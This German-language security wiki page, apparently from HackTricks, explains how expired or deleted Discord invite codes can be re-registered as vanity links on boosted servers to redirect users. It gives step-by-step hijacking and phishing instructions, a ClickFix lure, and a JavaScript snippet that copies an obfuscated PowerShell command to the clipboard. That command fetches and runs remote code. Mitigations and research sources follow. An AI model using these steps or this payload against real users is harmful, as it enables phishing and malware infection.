# <span class="translation-source-anchor" id="discord-invite-hijacking"></span>Hijacking von Discord-Einladungen

{{#include ../../banners/hacktricks-training.md}}

Beim Hijacking von Discord-Einladungen werden die Regeln zur Wiederverwendung benutzerdefinierter Vanity-Links ausgenutzt: Ein abgelaufener temporärer Einladungscode oder ein gelöschter permanenter Code, der nur aus Kleinbuchstaben und Ziffern besteht, kann auf einem Server mit Level-3-Boost als Vanity-Link registriert werden. Ein benutzerdefinierter Vanity-Link kann ebenfalls verfügbar werden, wenn der ursprüngliche Server seinen Level-3-Boost verliert; bei einer temporären Einladung mit Großbuchstaben kann ein Angreifer die Vanity-Variante in Kleinbuchstaben vorab registrieren, während die reguläre Einladung noch aktiv ist, die Weiterleitung beginnt jedoch erst, nachdem diese Einladung abgelaufen ist.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="invite-types-and-hijack-risk"></span>Einladungstypen und Hijacking-Risiko

Das beobachtete Risiko unterscheidet sich je nach Einladungstyp:<sup>[[1]](#references)[[2]](#references)</sup>

| Einladungstyp           | Für Hijacking anfällig? | Bedingung / Kommentare                                                                                       |
|-----------------------|-------------|------------------------------------------------------------------------------------------------------------|
| Temporärer Einladungslink | ✅          | Nach Ablauf wird der Code wieder verfügbar und kann von einem Server mit Boost erneut als Vanity-URL registriert werden. |
| Permanenter Einladungslink | ⚠️          | Wird der Code gelöscht und besteht er ausschließlich aus Kleinbuchstaben und Ziffern, kann er wieder verfügbar werden.        |
| Benutzerdefinierter Vanity-Link    | ✅          | Verliert der ursprüngliche Server seinen Level-3-Boost, wird seine Vanity-Einladung für eine neue Registrierung verfügbar.    |

## <span class="translation-source-anchor" id="exploitation-steps"></span>Schritte zur Ausnutzung

1. Aufklärung
   - Überwachen Sie öffentliche Quellen (Foren, soziale Medien, Telegram-Kanäle) auf Einladungslinks nach dem Muster `discord.gg/{code}` oder `discord.com/invite/{code}`.<sup>[[1]](#references)</sup>
   - Sammeln Sie interessante Einladungscodes (temporäre oder Vanity-Codes).<sup>[[1]](#references)</sup>
2. Vorabregistrierung
   - Erstellen Sie einen Discord-Server mit Level-3-Boost-Berechtigungen oder verwenden Sie einen vorhandenen.<sup>[[1]](#references)[[2]](#references)</sup>
   - Versuchen Sie unter **Servereinstellungen → Vanity-URL**, den gewünschten Einladungscode zuzuweisen. Wird er akzeptiert, ist der Code auf dem bösartigen Server reserviert.<sup>[[1]](#references)</sup>
3. Aktivierung des Hijackings
   - Warten Sie bei temporären Einladungen, bis die ursprüngliche Einladung abläuft (oder löschen Sie sie manuell, wenn Sie die Quelle kontrollieren).<sup>[[1]](#references)</sup>
   - Bei Codes mit Großbuchstaben kann die kleingeschriebene Variante sofort beansprucht werden, die Weiterleitung wird jedoch erst nach Ablauf aktiviert.<sup>[[1]](#references)</sup>
4. Stille Weiterleitung
   - Nutzer, die den alten Link aufrufen, werden nahtlos zum vom Angreifer kontrollierten Server geleitet, sobald die Übernahme aktiv ist.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="phishing-flow-via-discord-server"></span>Phishing-Ablauf über einen Discord-Server

1. Beschränken Sie die Serverkanäle so, dass nur ein **#verify** -Kanal sichtbar ist.<sup>[[1]](#references)</sup>
2. Setzen Sie einen Bot ein (z. B. **Safeguard#0786**), der Neuankömmlinge auffordert, sich per OAuth2 zu verifizieren.<sup>[[1]](#references)</sup>
3. Der Bot leitet Nutzer unter dem Vorwand eines CAPTCHA- oder Verifizierungsschritts auf eine Phishing-Website weiter (z. B. `captchaguard.me`).<sup>[[1]](#references)</sup>
4. Setzen Sie den **ClickFix** -UX-Trick ein:<sup>[[1]](#references)</sup>
   - Zeigen Sie eine Fehlermeldung für ein fehlerhaftes CAPTCHA an.
   - Leiten Sie Nutzer dazu an, den Dialog **Win+R** zu öffnen, einen vorbereiteten PowerShell-Befehl einzufügen und die Eingabetaste zu drücken.

### <span class="translation-source-anchor" id="clickfix-clipboard-injection-example"></span>Beispiel für eine ClickFix-Zwischenablage-Injektion

Die Kampagne verwendete JavaScript, um einen schädlichen PowerShell-Befehl in die Zwischenablage zu kopieren:<sup>[[1]](#references)</sup>

```javascript
// Copy malicious PowerShell command to clipboard
const cmd = `powershell -NoExit -Command "$r='NJjeywEMXp3L3Fmcv02bj5ibpJWZ0NXYw9yL6MHc0RHa';` +
            `$u=($r[-1..-($r.Length)]-join '');` +
            `$url=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($u));` +
            `iex (iwr -Uri $url)"`;
navigator.clipboard.writeText(cmd);
```

Dieser Ansatz vermeidet direkte Dateidownloads und nutzt vertraute UI-Elemente, um den Verdacht der Nutzer zu verringern.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="mitigations"></span>Schutzmaßnahmen

- Bevorzugen Sie permanente Einladungslinks und stellen Sie sicher, dass der Code mindestens einen Großbuchstaben enthält; gelöschte permanente Codes mit Großbuchstaben können nicht als Vanity-Links wiederverwendet werden.<sup>[[1]](#references)</sup>
- Rotieren Sie Einladungscodes regelmäßig und widerrufen Sie alte Links.
- Überwachen Sie den Boost-Status des Discord-Servers und die Beanspruchung von Vanity-URLs.<sup>[[1]](#references)[[2]](#references)</sup>
- Klären Sie Nutzer darüber auf, die Authentizität von Servern zu überprüfen und keine in die Zwischenablage eingefügten Befehle auszuführen.

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Vom Vertrauen zur Bedrohung: Gekaperte Discord-Einladungen für die mehrstufige Malware-Verbreitung](https://research.checkpoint.com/2025/from-trust-to-threat-hijacked-discord-invites-used-for-multi-stage-malware-delivery/)
- [2] [Benutzerdefinierter Einladungslink – Discord-Support](https://support.discord.com/hc/en-us/articles/115001542132-Custom-Invite-Link)

{{#include ../../banners/hacktricks-training.md}}
